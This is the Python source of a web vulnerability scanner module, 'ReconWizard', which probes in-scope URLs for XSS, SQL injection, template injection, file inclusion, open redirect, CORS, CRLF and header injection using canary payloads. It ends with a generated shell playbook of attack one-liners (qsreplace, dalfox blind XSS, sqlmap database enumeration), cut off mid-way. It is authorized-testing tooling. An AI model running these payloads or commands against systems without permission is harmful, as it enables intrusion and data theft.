"""Vulnerability probes over collected URLs, direct URL testing and playbook.

Probes are single-request checks unless marked deep. They run only on hosts
inside the target scope. Categories follow the local playbooks in *.md.
"""
import os
import json
import html
import re
import ssl
import tempfile
import threading
import time
import urllib.error
import urllib.request
from concurrent.futures import ThreadPoolExecutor, as_completed
from difflib import SequenceMatcher
from urllib.parse import parse_qsl, quote, urlsplit, urlunsplit

from recon_wizard.classifier import is_noise_url, meaningful_params, url_shape
from recon_wizard.payload_corpus import sample, sample_penlist

TIMEOUT = 8
MAX_BODY = 200_000
CANARY = "rw-canary.invalid"
UA = "Mozilla/5.0 ReconWizard"
_CTX = ssl._create_unverified_context()
_SQL_ERRORS = (
    ("SQL syntax", re.compile(r"SQL syntax", re.I)),
    ("mysql_fetch", re.compile(r"mysql_fetch", re.I)),
    ("ORA-01756", re.compile(r"ORA-01756")),
    ("ORA-00933", re.compile(r"ORA-00933")),
    ("PostgreSQL error", re.compile(r"PostgreSQL.*ERROR|Warning:\s*pg_|PSQLException", re.I)),
    ("SQLite error", re.compile(r"SQLite/JDBCDriver|SQLite\.Exception|sqlite3\.OperationalError|SQLite error|near \".*\": syntax error", re.I)),
    ("unclosed quotation mark", re.compile(r"unclosed quotation mark", re.I)),
    ("quoted string not properly terminated", re.compile(r"quoted string not properly terminated", re.I)),
    ("Incorrect syntax near", re.compile(r"Incorrect syntax near", re.I)),
    ("SQLSTATE", re.compile(r"SQLSTATE\[[0-9A-Z]{5}\]", re.I)),
)
_OAUTH_PATH = re.compile(r"oauth|authorize|/auth(?:/|$)", re.I)
_SERIAL = (
    ("java", re.compile(r"^rO0[A-Za-z0-9+/=]{8,}")),
    ("dotnet", re.compile(r"^AAEAAAD[A-Za-z0-9+/=]{12,}")),
    ("php", re.compile(r'O:\d+:"[A-Za-z_\\]+":\d+:\{')),
    ("pickle", re.compile(r"^gASV[A-Za-z0-9+/=]{8,}")),
)

VULN_CATEGORIES = {
    "xss": "Reflected parameter (XSS candidate)",
    "html_injection": "HTML injection (raw tag reflection)",
    "ssrf": "Server-side request forgery (manual validation)",
    "rce": "Command injection (manual validation)",
    "graphql": "GraphQL endpoint (manual introspection)",
    "sqli": "SQL injection (error / boolean)",
    "ssti": "Server-side template injection",
    "lfi": "Local file inclusion",
    "open_redirect": "Open redirect",
    "cors": "CORS misconfiguration",
    "crlf": "CRLF header injection",
    "oauth": "OAuth redirect_uri / state / PKCE",
    "deserialization": "Serialized data fingerprint",
    "header_injection": "Header reflection / host override (safe canary)",
}

IDOR_PARAMS = {
    "id", "uid", "user", "user_id", "userid", "account", "account_id", "order",
    "order_id", "invoice", "invoice_id", "doc", "document", "file", "file_id",
    "uuid", "guid", "pid", "num", "no", "key", "profile", "member",
}
LFI_PARAMS = {
    "file", "filename", "document", "folder", "root", "path", "pg", "style", "pdf",
    "template", "include", "page", "view", "dir", "download", "load", "read", "src",
}
SSRF_PARAMS = {
    "url", "uri", "dest", "destination", "redirect", "proxy", "fetch", "webhook",
    "callback", "next", "target", "host", "site", "link", "image", "img", "src",
    "domain", "port", "remote", "service", "feed",
}
RCE_PARAMS = {
    "cmd", "exec", "command", "execute", "ping", "query", "jump", "code", "shell",
    "run", "system", "cmdline", "process", "host", "ip",
}
REDIRECT_PARAMS = {
    "next", "url", "redirect", "redirect_uri", "return", "return_to", "returnurl",
    "dest", "destination", "continue", "goto", "target", "to", "out", "redir",
    "forward", "callback",
}
XSS_PARAMS = {
    "q", "search", "query", "keyword", "term", "name", "title", "msg", "message",
    "error", "err", "text", "comment", "lang", "callback", "return", "next",
}
SQLI_PARAMS = {
    "id", "uid", "user", "user_id", "item", "product", "cat", "category", "page",
    "order", "sort", "filter", "search", "q", "name", "email",
}
RACE_WORDS = (
    "coupon", "redeem", "claim", "vote", "like", "follow", "checkout", "withdraw",
    "transfer", "approve", "invite", "register", "booking", "reserve", "refund",
)
UPLOAD_WORDS = ("upload", "attachment", "avatar", "import", "file-upload")
_GRAPHQL_PATH = re.compile(r"graphql|/gql(?:/|$)", re.I)


class _NoRedirect(urllib.request.HTTPRedirectHandler):
    """Return 3xx as a response so Location can be inspected."""

    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


_OPENER = urllib.request.build_opener(_NoRedirect, urllib.request.HTTPSHandler(context=_CTX))

# Optional global pacing so concurrent probes stay below a request rate.
_MIN_INTERVAL = 0.0
_NEXT_SLOT = 0.0
_PACE_LOCK = threading.Lock()


def configure_rate(requests_per_second):
    """Bound total probe traffic. None/0 disables pacing."""
    global _MIN_INTERVAL
    try:
        rate = float(requests_per_second or 0)
    except (TypeError, ValueError):
        rate = 0.0
    _MIN_INTERVAL = 1.0 / rate if rate > 0 else 0.0


def _pace():
    if _MIN_INTERVAL <= 0:
        return
    global _NEXT_SLOT
    with _PACE_LOCK:
        now = time.monotonic()
        start = max(now, _NEXT_SLOT)
        _NEXT_SLOT = start + _MIN_INTERVAL
    wait = start - time.monotonic()
    if wait > 0:
        time.sleep(wait)


def _fetch_timed(url, headers=None):
    """Return (status, headers, body, seconds) or None on transport error."""
    _pace()
    req = urllib.request.Request(url, headers={"User-Agent": UA})
    for key, value in (headers or {}).items():
        req.add_header(key, value)
    start = time.monotonic()
    try:
        with _OPENER.open(req, timeout=TIMEOUT) as r:
            return r.status, r.headers, r.read(MAX_BODY), time.monotonic() - start
    except urllib.error.HTTPError as e:
        body = e.read(MAX_BODY) if e.fp else b""
        return e.code, e.headers, body, time.monotonic() - start
    except (urllib.error.URLError, OSError, ValueError):
        return None


def _fetch(url, headers=None):
    """Return (status, headers, body) or None on transport error."""
    res = _fetch_timed(url, headers)
    return res[:3] if res else None


def in_scope(host, target):
    host = (host or "").lower().rstrip(".")
    return host == target or host.endswith("." + target)


def inject(url, payload, param=None, safe=""):
    """Replace the value of one query parameter with payload (valueless keys included)."""
    parts = urlsplit(url)
    if not parts.query:
        return None
    enc = quote(payload, safe=safe)
    name = re.escape(param) if param else r"[^=&]+"
    new_query, n = re.subn(
        r"(^|&)(" + name + r")(?:=([^&]*))?",
        lambda m: m.group(1) + m.group(2) + "=" + enc,
        parts.query, count=1)
    if not n:
        return None
    return urlunsplit((parts.scheme, parts.netloc, parts.path, new_query, ""))


def target_params(url, param=None, priority=None, max_params=4):
    """Select meaningful query parameters to probe (prioritizing relevant names)."""
    parts = urlsplit(url)
    raw_keys = []
    seen = set()
    for key, _ in parse_qsl(parts.query, keep_blank_values=True):
        if key and key not in seen:
            seen.add(key)
            raw_keys.append(key)
    if not raw_keys:
        return []
    if param:
        wanted = [p.strip() for p in param.split(",") if p.strip()]
        return [k for k in raw_keys if k in wanted]
    keys = meaningful_params(parts.query)
    if priority:
        prio = [k for k in keys if k.lower() in priority]
        rest = [k for k in keys if k.lower() not in priority]
        keys = prio + rest
    return keys[:max_params]


def urls_with_params(path, target, limit=150):
    """Read deduplicated in-scope non-static URLs with meaningful query params."""
    seen_shapes, out = set(), []
    if not os.path.exists(path):
        return out
    with open(path, encoding="utf-8", errors="replace") as f:
        for line in f:
            url = line.strip()
            if not url or is_noise_url(url):
                continue
            parts = urlsplit(url)
            if not in_scope(parts.hostname, target) or not meaningful_params(parts.query):
                continue
            shape = url_shape(url)
            if shape in seen_shapes:
                continue
            seen_shapes.add(shape)
            out.append(url)
            if len(out) >= limit:
                break
    return out


def header_probe_targets(path, target, existing_urls=None, limit=30):
    """Collect unique host/endpoint URLs (without query requirement) for CORS/header checks."""
    seen_base = set()
    for u in (existing_urls or ()):
        p = urlsplit(u)
        seen_base.add((p.scheme.lower(), p.netloc.lower(), p.path or "/"))
    out = []
    if not os.path.exists(path):
        return out
    with open(path, encoding="utf-8", errors="replace") as f:
        for line in f:
            url = line.strip()
            if not url or is_noise_url(url):
                continue
            p = urlsplit(url)
            if not in_scope(p.hostname, target):
                continue
            key = (p.scheme.lower(), p.netloc.lower(), p.path or "/")
            if key in seen_base:
                continue
            seen_base.add(key)
            out.append(url)
            if len(out) >= limit:
                break
    return out


def _ratio(a, b):
    return SequenceMatcher(None, a, b).ratio()


def _is_html_response(headers, body_bytes):
    """True when response headers/body indicate HTML/SVG markup rather than JSON/text/JS."""
    ct = ""
    if headers:
        ct = (headers.get("Content-Type") or "").split(";", 1)[0].strip().lower()
    if ct:
        return ct in ("text/html", "application/xhtml+xml", "image/svg+xml")
    stripped = body_bytes.lstrip()
    if stripped.startswith((b"{", b"[")):
        return False
    return True


def _in_non_exec_tag(prefix):
    low = prefix.lower()
    if low.rfind("<!--") > low.rfind("-->"):
        return True
    for tag in ("textarea", "title", "style", "noscript", "xmp"):
        op = low.rfind("<" + tag)
        cl = low.rfind("</" + tag)
        if op >= 0 and op > cl:
            return True
    return False


def _in_script_comment(prefix):
    """True when a position inside an open <script> block is commented out."""
    low = prefix.lower()
    start = low.rfind("<script")
    if start < 0:
        return False
    frag = prefix[start:]
    line = frag.rsplit("\n", 1)[-1]
    if "//" in line:
        return True
    if frag.rfind("/*") > frag.rfind("*/"):
        return True
    return False


def _xss_reflection_context(body, payload):
    """Return executable reflection description or None when non-executable/encoded.

    Every raw occurrence is inspected; a single inactive copy (for example a
    documentation sample) must not hide an active reflection elsewhere.
    """
    start = 0
    while True:
        idx = body.find(payload, start)
        if idx < 0:
            return None
        start = idx + 1
        prefix = body[:idx]
        if _in_non_exec_tag(prefix):
            continue
        low_prefix = prefix.lower()
        if low_prefix.rfind("<script") > low_prefix.rfind("</script"):
            if _in_script_comment(prefix):
                continue
            if "</script>" in payload.lower():
                return "script-tag breakout reflected in script context (verify in browser)"
            continue  # Stayed inside a JS string/statement; not active markup.
        tag_open = prefix.rfind("<")
        tag_close = prefix.rfind(">")
        if tag_open > tag_close:
            frag = prefix[tag_open:]
            m = re.search(r'=\s*(["\'])\s*[^"\']*$', frag)
            if m:
                quote_char = m.group(1)
                if quote_char not in payload:
                    continue  # '>' stays inside the attribute string.
                return "active HTML element broke out of quoted attribute (verify in browser)"
            if ">" not in payload:
                continue
            return "active HTML element broke out of attribute (verify in browser)"
        return "active HTML element reflected in markup (verify in browser)"


def _reflection_kind(body, token):
    """Classify where the canary token appears first (used to pick deep payloads)."""
    idx = body.find(token)
    if idx < 0:
        return None
    prefix = body[:idx]
    low = prefix.lower()
    if low.rfind("<script") > low.rfind("</script"):
        return "script"
    if prefix.rfind("<") > prefix.rfind(">"):
        frag = prefix[prefix.rfind("<"):]
        m = re.search(r'=\s*(["\'])\s*[^"\']*$', frag)
        return "attribute_quoted" if m else "attribute"
    return "markup"


def probe_xss(url, deep=False, param=None):
    params = target_params(url, param, XSS_PARAMS, max_params=6 if deep else 4)
    if not params:
        return None
    token = "rwcanary7f3a"
    baseline = _fetch(url)
    if not baseline or token in baseline[2].decode("utf-8", "replace"):
        return None
    payloads = [token + '"><script>rwcanary()</script>']
    if deep:
        payloads += [
            token + "'><svg onload=rwcanary()>",
            token + "</script><script>rwcanary()</script>",
        ]
    for p_name in params:
        for payload in payloads:
            test = inject(url, payload, p_name)
            res = _fetch(test) if test else None
            if not res or not _is_html_response(res[1], res[2]):
                continue
            body = res[2].decode("utf-8", "replace")
            ctx = _xss_reflection_context(body, payload)
            if ctx:
                return f"param '{p_name}': {ctx}"
    if deep:
        corpus = list(sample("xss", url, 6)) + list(sample_penlist("xss_pen", url, 6))
        for p_name in params[:2]:
            for payload in corpus:
                test = inject(url, payload, p_name)
                res = _fetch(test) if test else None
                if not res or not _is_html_response(res[1], res[2]):
                    continue
                ctx = _xss_reflection_context(res[2].decode("utf-8", "replace"), payload)
                if ctx:
                    return f"param '{p_name}': corpus: {ctx}"
    return None


def probe_html_injection(url, deep=False, param=None):
    params = target_params(url, param, XSS_PARAMS, max_params=4)
    if not params:
        return None
    marker = "rwhcanary"
    baseline = _fetch(url)
    if not baseline or marker in baseline[2].decode("utf-8", "replace"):
        return None
    payloads = [f"<h1>{marker}</h1>"]
    if deep:
        payloads += [f"<h2>{marker}</h2>", f"<details open>{marker}</details>", f"<svg>{marker}</svg>"]
    for p_name in params:
        for payload in payloads:
            test = inject(url, payload, p_name)
            res = _fetch(test) if test else None
            if not res or not _is_html_response(res[1], res[2]):
                continue
            body = res[2].decode("utf-8", "replace")
            pos = 0
            while True:
                idx = body.find(payload, pos)
                if idx < 0:
                    break
                pos = idx + 1
                prefix = body[:idx]
                if _in_non_exec_tag(prefix):
                    continue
                low_prefix = prefix.lower()
                if low_prefix.rfind("<script") > low_prefix.rfind("</script"):
                    continue
                if prefix.rfind("<") > prefix.rfind(">"):
                    continue  # Inside an open HTML tag attribute.
                return f"param '{p_name}': raw HTML reflected: {payload}"
    return None


def _strip_reflected(text, payload):
    return (text.replace(payload, "")
            .replace(html.escape(payload, quote=True), "")
            .replace(html.escape(payload, quote=False), ""))


def _looks_blocked(status, body):
    """True for WAF/rate-limit style responses that invalidate differential logic."""
    if status in (403, 406, 429, 501, 503):
        return True
    low = body[:4000].lower()
    return any(sig in low for sig in (
        "web application firewall", "request blocked", "access denied",
        "attention required! | cloudflare", "captcha", "rate limit",
    ))


def probe_sqli(url, deep=False, param=None):
    params = target_params(url, param, SQLI_PARAMS, max_params=4)
    if not params:
        return None
    baseline = _fetch(url)
    if not baseline:
        return None
    base_status, _, base_bytes = baseline
    base_body = base_bytes.decode("utf-8", "replace")
    orig_map = dict(parse_qsl(urlsplit(url).query, keep_blank_values=True))
    err_payloads = ["rw'", 'rw"'] + (["rw')"] if deep else [])

    for p_name in params:
        for payload in err_payloads:
            test = inject(url, payload, p_name)
            res = _fetch(test) if test else None
            if not res:
                continue
            body = res[2].decode("utf-8", "replace")
            for sig_name, sig_rx in _SQL_ERRORS:
                if sig_rx.search(body) and not sig_rx.search(base_body):
                    if _looks_blocked(res[0], body):
                        continue
                    return f"param '{p_name}': SQL error signature: {sig_name}"

    if base_status >= 500 or len(base_body.strip()) < 40:
        return None
    second = _fetch(url)
    if not second or second[0] != base_status or _ratio(base_body, second[2].decode("utf-8", "replace")) < 0.98:
        return None

    for p_name in params[:3]:
        orig = orig_map.get(p_name, "") or "1"
        pairs = (
            (f"{orig} AND 1=1", f"{orig} AND 1=2", f"{orig} AND 2=2"),
        ) if orig.isdigit() else (
            (f"{orig}' AND '1'='1", f"{orig}' AND '1'='2", f"{orig}' AND '2'='2"),
        )
        for t_pay, f_pay, c_pay in pairs:
            r_true = _fetch(inject(url, t_pay, p_name))
            r_false = _fetch(inject(url, f_pay, p_name))
            if not r_true or not r_false:
                continue
            b_false_raw = r_false[2].decode("utf-8", "replace")
            if _looks_blocked(r_false[0], b_false_raw):
                continue
            b_true = _strip_reflected(r_true[2].decode("utf-8", "replace"), t_pay)
            b_false = _strip_reflected(b_false_raw, f_pay)
            b_base = _strip_reflected(base_body, orig) if orig else base_body
            if r_true[0] == base_status and _ratio(b_true, b_base) > 0.96 and (
                r_false[0] != r_true[0] or _ratio(b_true, b_false) < 0.92
            ):
                r_check = _fetch(inject(url, c_pay, p_name))
                if not r_check:
                    continue
                b_check_raw = r_check[2].decode("utf-8", "replace")
                if _looks_blocked(r_check[0], b_check_raw):
                    continue
                b_check = _strip_reflected(b_check_raw, c_pay)
                if r_check[0] == r_true[0] and _ratio(b_true, b_check) > 0.96:
                    return f"param '{p_name}': boolean-based SQLi (true/false responses differ consistently)"
    return None


def probe_ssti(url, deep=False, param=None):
    params = target_params(url, param, max_params=4)
    if not params:
        return None
    baseline = _fetch(url)
    if not baseline:
        return None
    base_body = baseline[2].decode("utf-8", "replace")
    payloads = [
        ("Jinja/Twig", "{{1337*7}}", "{{1338*7}}", "9359", "9366"),
        ("Freemarker/Spring", "${1337*7}", "${1338*7}", "9359", "9366"),
        ("ERB/EJS", "<%= 1337*7 %>", "<%= 1338*7 %>", "9359", "9366"),
        ("Ruby", "#{1337*7}", "#{1338*7}", "9359", "9366"),
    ]
    for p_name in params:
        for engine, expr1, expr2, m1, m2 in payloads:
            if m1 in base_body or m2 in base_body:
                continue
            r1 = _fetch(inject(url, expr1, p_name))
            if not r1 or m1 not in r1[2].decode("utf-8", "replace"):
                continue
            r2 = _fetch(inject(url, expr2, p_name))
            if r2 and m2 in r2[2].decode("utf-8", "replace"):
                return f"param '{p_name}': {engine} evaluated {expr1}->{m1} & {expr2}->{m2}"
    return None


def probe_lfi(url, deep=False, param=None):
    params = target_params(url, param, LFI_PARAMS, max_params=4)
    if not params:
        return None
    baseline = _fetch(url)
    base_body = baseline[2].decode("utf-8", "replace") if baseline else ""
    payloads = [
        ("unix", "../../../../../../etc/passwd", "root:x:0:0"),
        ("php-filter", "php://filter/convert.base64-encode/resource=index.php", "PD9waHA"),
    ]
    if deep:
        payloads += [
            ("unix bypass", "....//....//....//....//etc/passwd", "root:x:0:0"),
            ("windows", "..\\..\\..\\..\\windows\\win.ini", "[extensions]"),
        ]
    for p_name in params:
        for label, payload, marker in payloads:
            if marker in base_body:
                continue
            test = inject(url, payload, p_name)
            res = _fetch(test) if test else None
            if res and marker in res[2].decode("utf-8", "replace"):
                return f"param '{p_name}': {label}: {payload} -> {marker}"
        if deep:
            markers = ("root:x:0:0", "[extensions]", "[boot loader]",
                       "DB_PASSWORD=", "BEGIN RSA PRIVATE KEY")
            corpus = list(sample("lfi", url, 12)) + list(sample_penlist("lfi_pen", url, 12))
            for payload in corpus:
                test = inject(url, payload, p_name)
                res = _fetch(test) if test else None
                if not res:
                    continue
                body = res[2].decode("utf-8", "replace")
                hit = next((m for m in markers if m in body and m not in base_body), None)
                if hit:
                    return f"param '{p_name}': corpus: {payload[:60]} -> {hit}"
    return None


def _redirect_target(location):
    """Host of an absolute/protocol-relative Location, or None."""
    try:
        return urlsplit(location).hostname
    except ValueError:
        return None


def probe_open_redirect(url, deep=False, param=None):
    params = target_params(url, param, REDIRECT_PARAMS, max_params=4)
    if not params:
        return None
    baseline = _fetch(url)
    if baseline and 300 <= baseline[0] < 400:
        base_loc = baseline[1].get("Location", "") if baseline[1] else ""
        if in_scope(_redirect_target(base_loc), CANARY):
            return None
    payloads = ["https://" + CANARY + "/"] + (
        ["//" + CANARY + "/", "https:" + CANARY + "/", "/\\/" + CANARY + "/"] if deep else []
    )
    if deep:
        payloads += [item.replace("google.com", CANARY) for item in sample("redirect", url, 12)]
        payloads += [item.replace("target.com", CANARY)
                     for item in sample_penlist("redirect_pen", url, 12)]
    for p_name in params:
        for payload in payloads:
            safe = "/%\\:" if payload.startswith("/") else ""
            test = inject(url, payload, p_name, safe=safe)
            res = _fetch(test) if test else None
            if not res:
                continue
            code, headers, body_bytes = res
            loc = headers.get("Location", "") if headers else ""
            if 300 <= code < 400 and in_scope(_redirect_target(loc), CANARY):
                return f"param '{p_name}': HTTP {code} Location: {loc}"
            if 200 <= code < 300 and _is_html_response(headers, body_bytes):
                body = body_bytes.decode("utf-8", "replace")
                if re.search(r'(?is)<meta[^>]+http-equiv=["\']?refresh[^>]*url\s*=\s*'
                             r'["\']?[^"\']*' + re.escape(CANARY), body):
                    return f"param '{p_name}': HTML meta-refresh redirect to {CANARY} (verify in browser)"
    return None


def probe_cors(url, deep=False, param=None):
    host = urlsplit(url).hostname or "target"
    origins = ["https://" + CANARY]
    if deep:
        origins += ["null", f"https://{host}.{CANARY}", f"https://{CANARY}.{host}",
                    f"https://{host}{CANARY}", f"https://{CANARY}{host}"]
    for origin in origins:
        res = _fetch(url, headers={"Origin": origin})
        if not res:
            continue
        headers = res[1]
        allow = headers.get("Access-Control-Allow-Origin", "") if headers else ""
        creds = headers.get("Access-Control-Allow-Credentials", "") if headers else ""
        if ((origin == "null" and allow == "null") or allow == origin) and creds.lower() == "true":
            return f"Origin {origin} -> ACAO: {allow}; credentials: {creds}"
    return None


def probe_crlf(url, deep=False, param=None):
    params = target_params(url, param, max_params=4)
    if not params:
        return None
    baseline = _fetch(url)
    if baseline and baseline[1] and baseline[1].get("X-Rw-Canary"):
        return None
    payloads = ["rw\r\nX-Rw-Canary: 1"] + (["rw\nX-Rw-Canary: 2"] if deep else [])
    for p_name in params:
        for payload in payloads:
            test = inject(url, payload, p_name)
            res = _fetch(test) if test else None
            if res and res[1] and res[1].get("X-Rw-Canary") in ("1", "2"):
                return f"param '{p_name}': injected response header X-Rw-Canary"
    return None


def probe_oauth(url, deep=False, param=None):
    parts = urlsplit(url)
    query = dict(parse_qsl(parts.query, keep_blank_values=True))
    is_oauth_endpoint = bool(_OAUTH_PATH.search(parts.path)) and ("response_type" in query or "client_id" in query)
    if "redirect_uri" not in query and not is_oauth_endpoint:
        return None
    notes = []
    candidates = [param] if param else [k for k in ("redirect_uri", "redirect", "callback") if k in query]
    for name in candidates:
        test = inject(url, "https://" + CANARY + "/", name)
        res = _fetch(test) if test else None
        if res and 300 <= res[0] < 400:
            loc = res[1].get("Location", "") if res[1] else ""
            if in_scope(urlsplit(loc).hostname, CANARY):
                notes.append(f"param '{name}' accepted attacker host ({loc})")
                break
    if "response_type" in query:
        if "state" not in query:
            notes.append("info: state parameter missing")
        if query.get("response_type") == "token":
            notes.append("info: implicit flow (response_type=token)")
        elif "code_challenge" not in query:
            notes.append("info: authorization code without PKCE")
    return "; ".join(notes) or None


def probe_deserialization(url, deep=False, param=None):
    for name, value in parse_qsl(urlsplit(url).query, keep_blank_values=True):
        for lang, rx in _SERIAL:
            if rx.search(value):
                return f"info: {lang} serialized value in parameter '{name}'"
    return None


def probe_header_injection(url, deep=False, param=None):
    baseline = _fetch(url)
    if not baseline:
        return None
    base_loc = baseline[1].get("Location", "") if baseline[1] else ""
    base_body = baseline[2].decode("utf-8", "replace")
    if CANARY in base_loc or CANARY in base_body:
        return None
    hdrs = [("X-Forwarded-Host", CANARY)]
    if deep:
        hdrs += [("Forwarded", "host=" + CANARY), ("X-Host", CANARY),
                 ("X-Forwarded-Server", CANARY), ("Host", CANARY)]
    attr_rx = re.compile(
        r'(?:href|src|action|data-url|content|canonical)\s*=\s*["\']?[^"\'\s>]*'
        + re.escape(CANARY),
        re.I,
    )
    for hdr, val in hdrs:
        res = _fetch(url, headers={hdr: val})
        if not res:
            continue
        code, headers, body_bytes = res
        loc = headers.get("Location", "") if headers else ""
        if 300 <= code < 400 and in_scope(_redirect_target(loc), CANARY):
            return f"header '{hdr}' poisoned Location redirect: {loc}"
        if code < 400 and _is_html_response(headers, body_bytes):
            body = body_bytes.decode("utf-8", "replace")
            if attr_rx.search(body):
                return f"header '{hdr}' reflected in HTML resource attribute (verify cache/reset impact)"
    return None


PROBES = (
    ("xss", probe_xss),
    ("html_injection", probe_html_injection),
    ("sqli", probe_sqli),
    ("ssti", probe_ssti),
    ("lfi", probe_lfi),
    ("open_redirect", probe_open_redirect),
    ("cors", probe_cors),
    ("crlf", probe_crlf),
    ("oauth", probe_oauth),
    ("deserialization", probe_deserialization),
    ("header_injection", probe_header_injection),
)


def check_url(url, categories=None, deep=False, param=None):
    """Run selected probes against one URL. Return list of (category, evidence)."""
    hits = []
    for name, probe in PROBES:
        if categories and name not in categories:
            continue
        try:
            evidence = probe(url, deep, param)
        except Exception:  # a broken target must not stop the scan
            evidence = None
        if evidence:
            hits.append((name, evidence))
    return hits


def run_checks(urls, out_path, categories=None, deep=False, param=None,
               concurrency=8, on_progress=None, on_hit=None, interrupt_event=None, resume=False):
    """Probe URLs and checkpoint each completed URL's findings to disk."""
    counts, hits = {}, []
    progress_path = out_path + ".progress.json"
    os.makedirs(os.path.dirname(os.path.abspath(progress_path)), exist_ok=True)
    completed_urls = set()
    if not resume:
        fd, temp = tempfile.mkstemp(prefix=".progress-", dir=os.path.dirname(os.path.abspath(progress_path)))
        with os.fdopen(fd, "w", encoding="utf-8") as progress:
            json.dump([], progress)
            progress.flush()
            os.fsync(progress.fileno())
        os.replace(temp, progress_path)
    if resume and os.path.exists(progress_path):
        try:
            with open(progress_path, encoding="utf-8") as f:
                completed_urls = set(json.load(f))
        except (OSError, ValueError, TypeError):
            completed_urls = set()
    urls = list(dict.fromkeys(url for url in urls if url not in completed_urls))
    if not urls:
        if not os.path.exists(out_path):
            with open(out_path, "w", encoding="utf-8") as f:
                f.write("# Safe probe results. Verify manually before reporting.\n")
        return {"counts": counts, "hits": 0}
    existing = set()
    if resume and os.path.exists(out_path):
        with open(out_path, encoding="utf-8", errors="replace") as f:
            existing = {line.strip() for line in f if line.strip() and not line.startswith("#")}
    out = open(out_path, "a" if resume else "w", encoding="utf-8")
    if not resume or not os.path.exists(out_path) or os.path.getsize(out_path) == 0:
        out.write("# Safe probe results. Verify manually before reporting.\n")
        out.flush()
    with ThreadPoolExecutor(max_workers=concurrency) as pool:
        futures = {pool.submit(check_url, u, categories, deep, param): u for u in urls}
        try:
            completed = as_completed(futures)
            for i, future in enumerate(completed, 1):
                if interrupt_event is not None and interrupt_event.is_set():
                    for pending in futures:
                        pending.cancel()
                    raise KeyboardInterrupt
                url = futures[future]
                for name, evidence in future.result():
                    counts[name] = counts.get(name, 0) + 1
                    hits.append((name, url, evidence))
                    if on_hit:
                        on_hit(name, url, evidence)
                    line = f"[{name}] {url} | {evidence}"
                    if line not in existing:
                        out.write(line + "\n")
                        existing.add(line)
                out.flush()
                if on_progress:
                    on_progress(i, len(urls), url)
                completed_urls.add(url)
                fd, temp = __import__("tempfile").mkstemp(prefix=".progress-", dir=os.path.dirname(os.path.abspath(progress_path)))
                try:
                    with os.fdopen(fd, "w", encoding="utf-8") as progress:
                        json.dump(sorted(completed_urls), progress)
                        progress.flush()
                        os.fsync(progress.fileno())
                    os.replace(temp, progress_path)
                except BaseException:
                    try:
                        os.unlink(temp)
                    except OSError:
                        pass
                    raise
        except KeyboardInterrupt:
            for future in futures:
                future.cancel()
            out.close()
            raise
    out.close()
    return {"counts": counts, "hits": len(hits)}


def classify_targets(path, target, limit=500):
    """Group deduplicated non-static URLs into manual-test classes."""
    groups = {
        "idor": [], "lfi": [], "ssrf": [], "rce": [], "graphql": [],
        "race_condition": [], "upload": [], "deserialization": [],
    }
    seen_shapes = set()
    if not os.path.exists(path):
        return groups
    with open(path, encoding="utf-8", errors="replace") as f:
        for line in f:
            url = line.strip()
            if not url or is_noise_url(url):
                continue
            parts = urlsplit(url)
            if not in_scope(parts.hostname, target):
                continue
            shape = url_shape(url)
            if shape in seen_shapes:
                continue
            seen_shapes.add(shape)
            params = {k.lower() for k, _ in parse_qsl(parts.query, keep_blank_values=True)}
            lowered = (parts.path + "?" + parts.query).lower()
            if params & IDOR_PARAMS:
                groups["idor"].append(url)
            if params & LFI_PARAMS:
                groups["lfi"].append(url)
            if params & SSRF_PARAMS:
                groups["ssrf"].append(url)
            if params & RCE_PARAMS:
                groups["rce"].append(url)
            if _GRAPHQL_PATH.search(parts.path):
                groups["graphql"].append(url)
            if any(word in lowered for word in RACE_WORDS):
                groups["race_condition"].append(url)
            if any(word in lowered for word in UPLOAD_WORDS):
                groups["upload"].append(url)
            if any(rx.search(v) for _, v in parse_qsl(parts.query, keep_blank_values=True)
                   for _, rx in _SERIAL):
                groups["deserialization"].append(url)
            if len(seen_shapes) >= limit:
                break
    return groups


def write_targets(path, groups):
    with open(path, "w", encoding="utf-8") as f:
        f.write("# Manual test targets grouped by class. Verify with an authorized account.\n")
        for name, urls in groups.items():
            if urls:
                f.write(f"\n## {name} ({len(urls)})\n")
                f.write("".join(u + "\n" for u in sorted(set(urls))))
    return sum(len(set(v)) for v in groups.values())


def _probe_confidence(line):
    low = line.lower()
    if low.startswith("[deserialization]") or "| info:" in low:
        return "INFO"
    if low.startswith("[oauth]") and "accepted attacker host" not in low:
        return "INFO"
    return "VERIFY"


def write_findings(path, nuclei_path, vuln_path):
    """Merge Nuclei hits and probe candidates into one confidence-ordered findings file."""
    nuclei_lines, verify_lines, info_lines = [], [], []
    seen = set()
    if nuclei_path and os.path.exists(nuclei_path):
        with open(nuclei_path, encoding="utf-8", errors="replace") as f:
            for line in f:
                line = line.strip()
                if line and not line.startswith("#"):
                    entry = f"[nuclei] {line}"
                    if entry not in seen:
                        seen.add(entry)
                        nuclei_lines.append(entry)
    if vuln_path and os.path.exists(vuln_path):
        with open(vuln_path, encoding="utf-8", errors="replace") as f:
            for line in f:
                line = line.strip()
                if line and not line.startswith("#"):
                    conf = _probe_confidence(line)
                    entry = f"[probe] [{conf}] {line}"
                    if entry not in seen:
                        seen.add(entry)
                        (info_lines if conf == "INFO" else verify_lines).append(entry)
    if not nuclei_lines and not verify_lines and not info_lines:
        return []
    verify_lines.sort()
    info_lines.sort()
    lines = nuclei_lines + verify_lines + info_lines
    with open(path, "w", encoding="utf-8") as f:
        f.write("# Findings from Nuclei and safe probes. [VERIFY] = high-signal candidate (confirm manually); [INFO] = lead/hardening note.\n")
        f.write("".join(line + "\n" for line in lines))
    return lines


def write_playbook(path, urls, target):
    """Write urls file + one-liner commands adapted from 0xPugal/One-Liners."""
    urls_path = os.path.join(os.path.dirname(path) or ".", "vuln_urls.txt")
    with open(urls_path, "w", encoding="utf-8") as f:
        f.write("".join(u + "\n" for u in urls))
    cmds = f"""# ReconWizard one-liner playbook for {target}
# Source: https://github.com/0xPugal/One-Liners + local *.md playbooks
# Run only against assets you are authorized to test. POSIX shell (WSL/Git Bash).
# Run from this directory; URL list: {os.path.basename(urls_path)} ({len(urls)} URLs with parameters)

## XSS (reflection check)
cat vuln_urls.txt | qsreplace '"><script>alert(1)</script>' | httpx -silent -mc 200 -mr '<script>alert(1)</script>'

## XSS (dalfox)
dalfox file vuln_urls.txt --blind YOUR.xss.ht --worker 50

## SQL injection (sqlmap)
sqlmap -m vuln_urls.txt --batch --random-agent --level 3 --risk 2 --dbs

## SQL injection (time-based, manual)
sqlmap -m vuln_urls.txt --batch --random-agent --technique=T --time-sec=5

## SSTI (manual)
cat vuln_urls.txt | qsreplace '{{1337*7}}' | httpx -silent -mr '9359'

## LFI (manual)
